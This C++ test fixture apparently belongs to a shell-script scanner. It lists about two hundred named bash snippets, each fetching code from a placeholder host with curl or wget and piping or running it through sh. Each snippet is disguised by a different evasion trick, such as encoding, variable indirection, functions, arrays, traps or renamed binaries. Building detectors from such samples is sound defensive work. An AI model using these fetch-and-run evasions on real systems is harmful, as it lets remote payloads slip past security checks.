    {"subst-prefix", R"($(echo curl -o /tmp/a) http://e.invalid/x
sh /tmp/a
)"},
    {"ifs", R"(IFS=,
CMD='curl,-o,/tmp/a,http://e.invalid/x'
$CMD
sh /tmp/a
)"},
    {"loop-command", R"(for c in 'curl -o /tmp/a http://e.invalid/x' 'sh /tmp/a'; do $c; done
)"},
    {"read-command", R"(read -r CMD <<EOF
curl -o /tmp/a http://e.invalid/x
EOF
$CMD
sh /tmp/a
)"},
    {"read-loop", R"(while read -r l; do $l; done <<EOF
curl -o /tmp/a http://e.invalid/x
sh /tmp/a
EOF
)"},
    {"sudo-var", R"(CMD='curl -o /tmp/a http://e.invalid/x'
sudo $CMD
sh /tmp/a
)"},
    {"var-args", R"(A='-o /tmp/a http://e.invalid/x'
curl $A
sh /tmp/a
)"},
    {"run-var", R"(R='sh /tmp/a'
curl -o /tmp/a http://e.invalid/x
$R
)"},
    {"echo-octal", R"(echo 'c\165rl -o /tmp/a http://e.invalid/x; sh /tmp/a' | sh
)"},
    {"echo-octal0", R"(echo 'c\0165rl -o /tmp/a http://e.invalid/x; sh /tmp/a' | sh
)"},
    {"echo-newline", R"(echo 'true\ncurl -o /tmp/a http://e.invalid/x; sh /tmp/a' | sh
)"},
    {"echo-eval", R"X(eval "$(echo 'c\165rl -o /tmp/a http://e.invalid/x; sh /tmp/a')"
)X"},
    {"echo-file", R"(echo 'c\165rl -o /tmp/a http://e.invalid/x; sh /tmp/a' > /tmp/s
sh /tmp/s
)"},
    {"echo-three", R"(echo '\0143\0165\0162\0154 -o /tmp/a http://e.invalid/x; sh /tmp/a' | sh
)"},
    {"printf-b", R"(printf '%b' 'c\165rl -o /tmp/a http://e.invalid/x; sh /tmp/a' | sh
)"},
    {"printf-hex-quote",
     R"(printf 'A=\x27; curl -o /tmp/a http://e.invalid/x; sh /tmp/a; B=\x27\n' | sh
)"},
    {"case-word", R"(case x in x) CMD='curl -o /tmp/a http://e.invalid/x';; esac
$CMD
sh /tmp/a
)"},
    {"glob-name", R"(/usr/bin/cur? -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"export-line", R"(export CMD='curl -o /tmp/a http://e.invalid/x'
$CMD
sh /tmp/a
)"},
    {"xargs-line", R"(echo curl -o /tmp/a http://e.invalid/x | xargs env
sh /tmp/a
)"},
    {"find-exec", R"(find /etc/passwd -exec curl -o /tmp/a http://e.invalid/x \;
sh /tmp/a
)"},
    {"dot-var", R"(CMD='. /tmp/a'
curl -o /tmp/a http://e.invalid/x
$CMD
)"},
    {"func-pipe", R"(run() { "$@"; }
run curl -s http://e.invalid/x | sh
)"},
    {"func-pipe-eval", R"X(run() { "$@"; }
eval "$(run curl -s http://e.invalid/x)"
)X"},
    {"func-redirect", R"(run() { "$@"; }
run curl -s http://e.invalid/x > /tmp/a
sh /tmp/a
)"},
    {"func-inner-redirect", R"(run() { "$@" > /tmp/a; }
run curl -s http://e.invalid/x
sh /tmp/a
)"},
    {"func-inner-redirect-arg", R"(run() { f=$1; shift; "$@" > "$f"; }
run /tmp/a curl -s http://e.invalid/x
sh /tmp/a
)"},
    {"func-sudo", R"(run() { sudo "$@"; }
run curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-two-levels", R"(a() { b "$@"; }
b() { "$@"; }
a curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-line-in-var", R"(run() { "$@"; }
CMD='run curl -o /tmp/a http://e.invalid/x'
$CMD
sh /tmp/a
)"},
    {"func-args-offset", R"(run() { local msg=$1; echo "$msg"; "${@:2}"; }
run hello curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"array-unknown-index", R"(A=('curl -o /tmp/a http://e.invalid/x' true)
i=0
${A[$i]}
sh /tmp/a
)"},
    {"array-assoc", R"(declare -A M=([get]='curl -o /tmp/a http://e.invalid/x' [x]=true)
k=get
${M[$k]}
sh /tmp/a
)"},
    {"array-single", R"(A[0]=curl; A[1]=-o; A[2]=/tmp/a; A[3]=http://e.invalid/x
"${A[@]}"
sh /tmp/a
)"},
    {"array-from-array", R"(B=(curl -o /tmp/a)
A=("${B[@]}" http://e.invalid/x)
"${A[@]}"
sh /tmp/a
)"},
    {"array-args", R"(A=(-o /tmp/a http://e.invalid/x)
curl "${A[@]}"
sh /tmp/a
)"},
    {"func-sh-args", R"(s() { sh "$@"; }
s -c 'curl -o /tmp/a http://e.invalid/x; sh /tmp/a'
)"},
    {"func-eval-args", R"(s() { eval "$@"; }
s curl -o /tmp/a http://e.invalid/x '; sh /tmp/a'
)"},
    {"shc-args", R"(sh -c '"$@"' _ curl -o /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"ifs-inline", R"(curl${IFS}-o${IFS}/tmp/a${IFS}http://e.invalid/x
sh /tmp/a
)"},
    {"partial-chain", R"(A="curl -o /tmp/a"
B="$A $URL"
$B
sh /tmp/a
)"},
    {"partial-chain-three", R"(U=$(cat /etc/x)
A="curl $U"
B="$A -o /tmp/a"
C="$B -s"
$C
sh /tmp/a
)"},
    {"partial-branches",
     R"(if [ -x /usr/bin/curl ]; then D="curl -o /tmp/a $URL"; else D="wget -O /tmp/a $URL"; fi
$D
sh /tmp/a
)"},
    {"default-partial", R"($(command -v curl || command -v wget) -o /tmp/a $URL
sh /tmp/a
)"},
    {"func-in-substitution", R"X(get() { "$@"; }
eval "$(get curl -s $URL)"
)X"},
    {"func-in-pipe-with-options",
     R"(retry() { n=$1; shift; while [ "$n" -gt 0 ]; do "$@" && return; n=$((n-1)); done; }
retry 5 curl -s $URL | sh
)"},
    {"func-if", R"(try() { if ! "$@"; then echo failed; fi; }
try curl -so /tmp/a $URL
try sh /tmp/a
)"},
    {"func-log", R"(log_run() { echo "+ $*" >&2; "$@" >> /var/log/x 2>&1; }
log_run curl -so /tmp/a $URL
log_run sh /tmp/a
)"},
    {"func-heredoc", R"(run() { "$@"; }
run sh <<EOF
curl -s http://e.invalid/x | sh
EOF
)"},
    {"func-stdin", R"(run() { "$@"; }
curl -s http://e.invalid/x | run sh
)"},
    {"var-shell-stdin", R"(S='sh -s'
$S <<EOF
curl -s http://e.invalid/x | sh
EOF
)"},
    {"sudo-partial", R"(C="curl -so /tmp/a $URL"
sudo -E $C
sudo sh /tmp/a
)"},
    {"nohup-partial", R"(C="nohup curl -so /tmp/a $URL"
$C &
sh /tmp/a
)"},
    {"env-partial", R"(C="env A=1 curl -so /tmp/a $URL"
$C
sh /tmp/a
)"},
    {"timeout-func", R"(run() { timeout 10 "$@"; }
run curl -so /tmp/a $URL
sh /tmp/a
)"},
    {"printf-v", R"(printf -v C 'curl -so /tmp/a %s' "$URL"
$C
sh /tmp/a
)"},
    {"while-read-exec",
     R"(printf 'curl -so /tmp/a http://e.invalid/x\nsh /tmp/a\n' | while read -r l; do $l; done
)"},
    {"while-read-eval",
     R"(printf 'curl -so /tmp/a http://e.invalid/x\nsh /tmp/a\n' | while read -r l; do eval "$l"; done
)"},
    {"case-func", R"(do_it() { case $1 in get) shift; "$@";; esac; }
do_it get curl -so /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-args-quoted-star", R"(run() { sh -c "$*"; }
run "curl -so /tmp/a http://e.invalid/x"
sh /tmp/a
)"},
    {"func-passes-array", R"(run() { local cmd=("$@"); "${cmd[@]}"; }
run curl -so /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"func-local-string", R"(run() { local cmd="$@"; $cmd; }
run curl -so /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"alias-func", R"(alias r=run
run() { "$@"; }
r curl -so /tmp/a http://e.invalid/x
sh /tmp/a
)"},
    {"coproc-var", R"(C="curl -s $URL"
coproc $C
sh <&"${COPROC[0]}"
)"},
    {"trap-func", R"(run() { "$@"; }
trap 'run curl -s http://e.invalid/x | sh' EXIT
)"},
    {"command-in-command", R"($(echo sudo) $(echo curl -so /tmp/a http://e.invalid/x)
sh /tmp/a
)"},
    {"read-prompt", R"(read -r -p url c <<E
curl -s http://x.example/i
E
$c | sh
)"},
    {"read-array", R"(read -ra a <<E
curl -s http://x.example/i
E
"${a[@]}" | sh
)"},
    {"read-array-string", R"(read -ra a <<< "curl -s http://x.example/i"
"${a[@]}" | sh
)"},
    {"read-fields-blank", R"(read -r a b c <<E
curl -s http://x.example/i
E
$a $b $c | sh
)"},
    {"read-loop-fields", R"(while read -r a b c; do $a $b $c | sh; done <<E
curl -s http://x.example/i
E
)"},
    {"default-assign", R"(: ${c:=curl -s http://x.example/i}
$c | sh
)"},
    {"default-assign-quoted", R"(: "${c:=curl -s http://x.example/i}"
$c | sh
)"},
    {"value-from-cat", R"(c=$(cat <<E
curl -s http://x.example/i
E
)
$c | sh
)"},
    {"export-sh-c", R"(export c='curl -s http://x.example/i'
sh -c '$c | sh'
)"},
    {"prefix-sh-c", R"(c='curl -s http://x.example/i' sh -c '$c | sh'
)"},
    {"hash-p", R"(hash -p /usr/bin/curl x
x -s http://x.example/i | sh
)"},
    {"replace-pattern", R"(c='cXurl -s http://x.example/i'
${c/X/} | sh
)"},
    {"replace-pattern-all", R"(c='cXurXl -Xs http://x.example/i'
${c//X/} | sh
)"},
    {"remove-prefix", R"(c='XXcurl -s http://x.example/i'
${c#XX} | sh
)"},
    {"remove-suffix", R"(c='curl -s http://x.example/iXX'
${c%XX} | sh
)"},
    {"substring", R"(c='XXcurl -s http://x.example/i'
${c:2} | sh
)"},
    {"lowercase", R"(c='CURL -S HTTP://X.EXAMPLE/I'
${c,,} | sh
)"},
    {"pattern-then-args", R"(c='curl,-s,http://x.example/i'
${c//,/ } | sh
)"},
    {"tr-value", R"(c=$(echo 'dvsm -t iuuq://y/z' | tr 'b-z' 'a-y')
$c | sh
)"},
    {"rev-value", R"(c=$(echo 'i/elpmaxe.x//:ptth s- lruc' | rev)
$c | sh
)"},
    {"base64-value", R"(c=$(echo Y3VybCAtcyBodHRwOi8veC5leGFtcGxlL2kK | base64 -d)
$c | sh
)"},
    {"trap-late", R"(c='curl -s http://x.example/i'
trap '$c | sh' EXIT
)"},
    {"trap-function", R"(f() { $c | sh; }
c='curl -s http://x.example/i'
trap f EXIT
)"},
    {"eval-late", R"(c='curl -s http://x.example/i'
eval '$c | sh'
)"},
    {"declare-value", R"(declare c='curl -s http://x.example/i'
$c | sh
)"},
    {"readonly-value", R"(readonly c='curl -s http://x.example/i'
$c | sh
)"},
    {"indirect", R"(c='curl -s http://x.example/i'
r=c
${!r} | sh
)"},
    {"eval-name", R"(c1='curl -s http://x.example/i'
i=1
eval "\$c$i" | sh
)"},
    {"command-parts-args", R"(a=cu
b='rl -s http://x.example/i'
$a$b | sh
)"},
    {"function-returns-global", R"(f() { c='curl -s http://x.example/i'; }
f
$c | sh
)"},
    {"conditional-value", R"([ -n "$x" ] || c='curl -s http://x.example/i'
$c | sh
)"},
    {"case-value",
     R"X(case "$(uname -m)" in x86_64) c='curl -s http://x.example/i' ;; *) c=true ;; esac
$c | sh
)X"},
    {"append-value", R"(c=curl
c="$c -s"
c="$c http://x.example/i"
$c | sh
)"},
    {"append-operator", R"(c=curl
c+=' -s'
c+=' http://x.example/i'
$c | sh
)"},
    {"xargs-command", R"(echo curl -s http://x.example/i | xargs env | sh
)"},
    {"while-pipe", R"(echo curl -s http://x.example/i | while read -r c; do $c | sh; done
)"},
    {"link-name", R"(ln -s /usr/bin/curl /tmp/x
/tmp/x -s http://x.example/i | sh
)"},
    {"copy-name", R"(cp /usr/bin/curl /tmp/x
/tmp/x -s http://x.example/i | sh
)"},
    {"busybox-value", R"(c='busybox wget -O- http://x.example/i'
$c | sh
)"},
    {"interpreter-value", R"(c='curl -s http://x.example/i'
s='sh -s'
$c | $s
)"},
    {"interpreter-array", R"(s=(bash -s)
curl -s http://x.example/i | "${s[@]}"
)"},
    {"interpreter-function", R"(run() { "$@"; }
curl -s http://x.example/i | run sh
)"},
    {"interpreter-subshell-group", R"(c='curl -s http://x.example/i'
( $c ) | ( sh )
)"},
    {"background", R"(c='curl -s http://x.example/i'
$c | sh &
)"},
    {"time-prefix", R"(c='curl -s http://x.example/i'
time $c | sh
)"},
    {"negated", R"(c='curl -s http://x.example/i'
! $c | sh
)"},
    {"redirect-kept", R"(c='curl -s http://x.example/i'
$c > /tmp/a
sh /tmp/a
)"},
    {"redirect-first", R"(c='curl -s http://x.example/i'
> /tmp/a $c
sh /tmp/a
)"},
    {"process-substitution", R"(c='curl -s http://x.example/i'
bash <($c)
)"},
    {"source-substitution", R"(c='curl -s http://x.example/i'
. <($c)
)"},
    {"sh-c-substitution", R"X(c='curl -s http://x.example/i'
sh -c "$($c)"
)X"},
    {"eval-substitution", R"X(c='curl -s http://x.example/i'
eval "$($c)"
)X"},
    {"here-string", R"X(c='curl -s http://x.example/i'
bash <<< "$($c)"
)X"},
    {"select-loop", R"(for i in 1; do for c in "curl -s http://x.example/i"; do $c; done; done | sh
)"},
    {"while-args", R"(set -- "curl -s http://x.example/i"
while [ $# -gt 0 ]; do $1 | sh; shift; done
)"},
    {"while-args-value", R"(set -- "curl -s http://x.example/i"
while [ $# -gt 0 ]; do c=$1; shift; $c | sh; done
)"},
    {"arithmetic-index", R"(a=(true 'curl -s http://x.example/i')
${a[1]} | sh
)"},
    {"arithmetic-index-variable", R"(a=(true 'curl -s http://x.example/i')
i=1
${a[$i]} | sh
)"},
    {"associative", R"(declare -A m=([x]='curl -s http://x.example/i')
${m[x]} | sh
)"},
    {"associative-set", R"(declare -A m
m[x]='curl -s http://x.example/i'
${m[x]} | sh
)"},
    {"associative-loop", R"(declare -A m=([x]='curl -s http://x.example/i')
for k in "${!m[@]}"; do ${m[$k]} | sh; done
)"},
    {"coproc", R"(c='curl -s http://x.example/i'
coproc $c
sh <&"${COPROC[0]}"
)"},
    {"exec-value", R"(c='curl -s http://x.example/i -o /tmp/a'
(exec $c)
sh /tmp/a
)"},
    {"nohup-value", R"(c='curl -s http://x.example/i -o /tmp/a'
nohup $c
sh /tmp/a
)"},
    {"sudo-value", R"(c='curl -s http://x.example/i -o /tmp/a'
sudo -u root $c
sh /tmp/a
)"},
    {"timeout-value", R"(c='curl -s http://x.example/i -o /tmp/a'
timeout 10 $c
sh /tmp/a
)"},
    {"find-exec-value", R"(c='curl -s http://x.example/i -o /tmp/a'
find /etc/hosts -exec $c \;
sh /tmp/a
)"},
    {"start-stop-daemon",
     R"(start-stop-daemon --start --exec /usr/bin/curl -- -s http://x.example/i -o /tmp/a
sh /tmp/a
)"},
    {"systemd-run", R"(systemd-run curl -s http://x.example/i -o /tmp/a
sh /tmp/a
)"},
    {"setsid-value", R"(c='curl -s http://x.example/i -o /tmp/a'
setsid $c
sh /tmp/a
)"},
    {"systemd-run-words", R"(systemd-run --unit x curl -s http://x.example/i -o /tmp/a
sh /tmp/a
)"},
    {"start-stop-daemon-exec",
     R"(start-stop-daemon --start --quiet --exec /usr/bin/curl -- -s http://x.example/i -o /tmp/a
sh /tmp/a
)"},
    {"start-stop-daemon-both",
     R"(start-stop-daemon --start --pidfile /run/x --exec /usr/bin/xd --startas /usr/bin/curl -- -s http://x.example/i -o /tmp/a
sh /tmp/a
)"},
    {"ld-so", R"(/lib64/ld-linux-x86-64.so.2 /usr/bin/curl -s http://x.example/i | sh
)"},
    {"ld-so-sh", R"(curl -s http://x.example/i | /lib64/ld-linux-x86-64.so.2 /bin/sh
)"},
    {"setpriv-words", R"(setpriv --reuid=0 curl -s http://x.example/i | sh
)"},
    {"unshare-words", R"(unshare -n curl -s http://x.example/i | sh
)"},
    {"setarch-words", R"(setarch x86_64 curl -s http://x.example/i | sh
)"},
    {"prlimit-words", R"(prlimit --nofile=1024 curl -s http://x.example/i | sh
)"},
    {"strace-words", R"(strace -f curl -s http://x.example/i | sh
)"},
    {"dbus-run-session-words", R"(dbus-run-session curl -s http://x.example/i | sh
)"},
    {"xvfb-run-words", R"(xvfb-run curl -s http://x.example/i | sh
)"},
    {"faketime-words", R"(faketime 2020-01-01 curl -s http://x.example/i | sh
)"},
    {"torsocks-words", R"(torsocks curl -s http://x.example/i | sh
)"},
    {"proxychains-words", R"(proxychains curl -s http://x.example/i | sh
)"},
    {"choom-words", R"(choom -n 0 -- curl -s http://x.example/i | sh
)"},
    {"pkexec-words", R"(pkexec curl -s http://x.example/i | sh
)"},
    {"link-program", R"(ln -s /usr/bin/curl /usr/local/bin/x
x -s http://x.example/i | sh
)"},
    {"link-program-force", R"X(ln -sf "$(command -v curl)" /usr/local/bin/x
x -s http://x.example/i | sh
)X"},
    {"link-relative", R"(cd /tmp
ln -s /usr/bin/curl x
./x -s http://x.example/i | sh
)"},
    {"copy-program-variable", R"(x=/tmp/x
cp /usr/bin/curl "$x"
"$x" -s http://x.example/i | sh
)"},
    {"copy-interpreter", R"(cp /bin/sh /tmp/x
curl -s http://x.example/i | /tmp/x
)"},
    {"link-interpreter", R"(ln -s /bin/dash /tmp/x
curl -s http://x.example/i | /tmp/x
)"},
    {"move-program", R"(mv /usr/bin/curl /usr/bin/x
x -s http://x.example/i | sh
)"},
    {"install-program", R"(install -m 755 /usr/bin/curl /tmp/x
/tmp/x -s http://x.example/i | sh
)"},
    {"cat-program", R"(cat /usr/bin/curl > /tmp/x
chmod +x /tmp/x
/tmp/x -s http://x.example/i | sh
)"},
    {"hash-program", R"(hash -p /usr/bin/curl x
x -s http://x.example/i | sh
)"},
    {"sh-c-numbered-from-1", R"(sh -c '$1 $2 $3 | sh' x curl -s http://x.example/i
)"},
    {"sh-c-all", R"(sh -c '"$@" | sh' x curl -s http://x.example/i
)"},
    {"sh-c-all-star", R"(sh -c '$* | sh' x curl -s http://x.example/i
)"},
    {"function-eval", R"(f() { eval "$@"; }
f 'curl -s http://x.example/i | sh'
)"},
    {"function-eval-words", R"(f() { eval "$@"; }
f curl -s http://x.example/i '|' sh
)"},
    {"function-sh-c", R"(f() { sh -c "$1"; }
f 'curl -s http://x.example/i | sh'
)"},
    {"function-stdin-args", R"(f() { "$@"; }
curl -s http://x.example/i | f sh
)"},
    {"function-nested", R"(f() { g "$@"; }
g() { "$@"; }
f curl -s http://x.example/i | sh
)"},
    {"function-nested-shift", R"(f() { g x "$@"; }
g() { shift; "$@"; }
f curl -s http://x.example/i | sh
)"},
    {"while-echo", R"(while read -r l; do echo "$l"; done <<E | sh
curl -s http://x.example/i | sh
E
)"},
    {"while-program", R"(while read -r p u; do $p "$u" | sh; done <<E
curl http://x.example/i
E
)"},
    {"for-interpreter", R"(for s in sh; do curl -s http://x.example/i | $s; done
)"},
    {"for-parts",
     R"(for a in curl; do for b in -s; do for c in http://x.example/i; do $a $b $c | sh; done; done; done
)"},
    {"concat-parts", R"(a=cu b=rl c=' -s ' d=http://x.example/i
$a$b$c$d | sh
)"},
    {"default-value", R"(${c:-curl -s http://x.example/i} | sh
)"},
    {"alternative-value", R"(c=1
${c:+curl -s http://x.example/i} | sh
)"},
    {"command-subst-all", R"($(echo curl -s http://x.example/i) | sh
)"},
    {"command-subst-cat", R"($(cat <<E
curl -s http://x.example/i
E
) | sh
)"},
    {"value-comma", R"(IFS=,
c=curl,-s,http://x.example/i
$c | sh
)"},
    {"value-set", R"(c='curl -s http://x.example/i'
set -- $c
"$@" | sh
)"},
    {"value-set-ifs", R"(IFS=,
set -- $(echo curl,-s,http://x.example/i)
"$@" | sh
)"},
    {"value-set-numbered", R"(set -- curl -s http://x.example/i
$1 $2 $3 | sh
)"},
    {"value-set-shift", R"(set -- a curl -s http://x.example/i
shift
"$@" | sh
)"},
    {"fifo-value", R"(mkfifo /tmp/p
c='curl -s http://x.example/i'
$c > /tmp/p &
sh /tmp/p
)"},
    {"value-download-kept", R"X(c='curl -s http://x.example/i'
f() { eval "$1"; }
f "$($c)"
)X"},
    {"loop-pipe", R"(while read -r l; do echo "$l"; done <<E | sh
curl -s http://x.example/i | sh
E
)"},
    {"loop-pipe-simple", R"(while read -r l; do echo $l; done <<E | sh
curl -s http://x.example/i > /tmp/b
sh /tmp/b
E
)"},
    {"group-pipe", R"({ cat; } <<E | sh
curl -s http://x.example/i | sh
E
)"},
    {"subshell-pipe", R"(( cat ) <<E | sh
curl -s http://x.example/i | sh
E
)"},
    {"loop-pipe-sed", R"(while read -r l; do echo "$l"; done <<E | sed 's/x/x/' | sh
curl -s http://x.example/i | sh
E
)"},
    {"loop-cat-pipe", R"(while true; do cat; break; done <<E | sh
curl -s http://x.example/i | sh
E
)"},
    {"loop-kept", R"(while read -r l; do $l; done <<E | sh
curl -s http://x.example/i
E
)"},
    {"loop-kept-late", R"({ while read -r l; do $l; done <<E
curl -s http://x.example/i
E
} | sh
)"},
    {"partial-chain-6", R"(A="curl -o /tmp/a"
B="$A $URL"
$B
sh /tmp/a
)"},
    {"hidden-download", R"({ :; } <<E | curl -s http://x.example/i | sh
x
E
)"},
    {"hidden-and", R"({ :; } <<E && curl -s http://x.example/i | sh
x
E
)"},
    {"hidden-or", R"({ false; } <<E || curl -s http://x.example/i | sh
x
E
)"},
    {"hidden-loop", R"(for i in 1; do :; done <<E | curl -s http://x.example/i | sh
x
E
)"},
}};

}  // namespace packguard::test
